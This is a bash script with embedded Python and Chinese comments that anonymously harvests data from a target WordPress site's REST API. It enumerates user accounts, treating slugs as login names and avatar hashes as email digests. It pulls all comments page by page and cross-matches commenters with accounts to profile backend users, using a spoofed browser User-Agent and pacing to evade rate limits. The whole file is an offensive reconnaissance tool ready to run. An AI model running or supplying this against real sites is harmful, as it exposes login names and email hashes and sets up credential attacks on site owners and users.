#!/usr/bin/env bash
# WordPress REST 匿名信息面收割：users 账号画像 + comments 全量枚举（X-WP-Total 先计数再取数）
# 用法: bash wp_rest_comments_users_anon_harvest.sh https://<TARGET> [max_pages]
# 前置: 目标为 WordPress 且 /wp-json/ 可达；零 Cookie / 零 Authorization；全程只读 GET。
#       执行机有系统代理时必须 --noproxy '*'（本脚本已内置），否则代理页会造成假 200。
set -u
T="${1:?usage: $0 https://<host> [max_pages]}"
MAXP="${2:-5}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
C=(curl -sk -m 20 --noproxy '*' -A "$UA")
OUT=./wp_anon_harvest.$$
mkdir -p "$OUT"

echo "== 0) 可达性/指纹（200 + 路由表才算 REST 面打开）=="
"${C[@]}" -o "$OUT/root.json" -D "$OUT/root.h" -w 'wp-json root: %{http_code} %{size_download}B\n' "$T/wp-json/"
"${C[@]}" -o /dev/null -D "$OUT/posts.h" -w 'posts?per_page=1: %{http_code}\n' "$T/wp-json/wp/v2/posts?per_page=1"
grep -i '^x-wp-total' "$OUT/posts.h" || echo "(no x-wp-total: 可能被 CDN 改写成 HTML 或被插件关闭 REST)"

echo
echo "== 1) users 匿名枚举（slug 即登录名；avatar hash = 邮箱摘要）=="
"${C[@]}" -o "$OUT/users.json" -D "$OUT/users.h" "$T/wp-json/wp/v2/users?per_page=100"
grep -iE '^(HTTP|x-wp-total)' "$OUT/users.h"
python3 - "$OUT/users.json" <<'PY'
import sys, json
try:
    d = json.load(open(sys.argv[1]))
except Exception:
    print("[!] 非 JSON：改走 /index.php?rest_route=/wp/v2/users&per_page=100"); raise SystemExit(0)
if not isinstance(d, list):
    print("[!] 非数组（rest_cannot_access / rest_disabled 等）：该面不成立"); raise SystemExit(0)
print(f"[+] {len(d)} 个可公开作者账号")
for u in d:
    av = (u.get('avatar_urls') or {})
    h = list(av.values())[0].rsplit('/', 1)[-1].split('?')[0] if av else ''
    kind = {32: 'MD5', 64: 'SHA256'}.get(len(h), f'len{len(h)}')
    print(f"  id={u.get('id')} slug={u.get('slug')} name={u.get('name')} avatar_hash({kind})={h[:16]}...")
PY

sleep 2

echo
echo "== 2) comments 总数（只取响应头，不拉全量）=="
"${C[@]}" -o "$OUT/c1.json" -D "$OUT/c1.h" "$T/wp-json/wp/v2/comments?per_page=1"
grep -iE '^(HTTP|x-wp-total)' "$OUT/c1.h"
TOTALP=$(grep -i '^x-wp-totalpages' "$OUT/c1.h" | tr -dc '0-9' || true)
PAGES=$(( ${TOTALP:-1} < MAXP ? ${TOTALP:-1} : MAXP ))
echo "[i] x-wp-totalpages=$TOTALP  本次最多取 $PAGES 页（MAXP=$MAXP）"

echo
echo "== 3) 分页拉评论（1.5s 间隔，遇 429 立即停）=="
for p in $(seq 1 "$PAGES"); do
  sleep 1.5
  code=$("${C[@]}" -o "$OUT/comments_p$p.json" -w '%{http_code}' \
        "$T/wp-json/wp/v2/comments?per_page=100&page=$p&orderby=date&order=desc")
  echo "  page=$p -> HTTP $code"
  [ "$code" = "429" ] && { echo "[!] 429 限流，停止（不要把 429 当阴性）"; break; }
done

python3 - "$OUT" <<'PY'
import sys, json, glob, os
d = sys.argv[1]
rows, users = [], {}
up = os.path.join(d, 'users.json')
try:
    for u in json.load(open(up)): users[u['id']] = u['slug']
except Exception: pass
for f in sorted(glob.glob(os.path.join(d, 'comments_p*.json'))):
    try: arr = json.load(open(f))
    except Exception: continue
    if isinstance(arr, list): rows += arr
print(f"[+] 取回评论 {len(rows)} 条")
registered = {}
for c in rows:
    a = c.get('author') or 0
    if a:
        registered.setdefault(a, []).append(c.get('author_name'))
    av = (c.get('author_avatar_urls') or {})
    h = list(av.values())[0].rsplit('/', 1)[-1].split('?')[0] if av else ''
    print(f"  id={c.get('id')} post={c.get('post')} author_id={a} author_name={c.get('author_name')} "
          f"date={c.get('date')} avatar_hash={h[:16]}...")
if registered:
    print("[!] 注册用户参与的评论（author>0），与 users 表交叉即得后台账号行为画像：")
    for a, names in registered.items():
        print(f"  user_id={a} slug={users.get(a,'(未列入 public users)')} 评论数={len(names)}")
PY

echo
echo "[i] 产出目录: $OUT"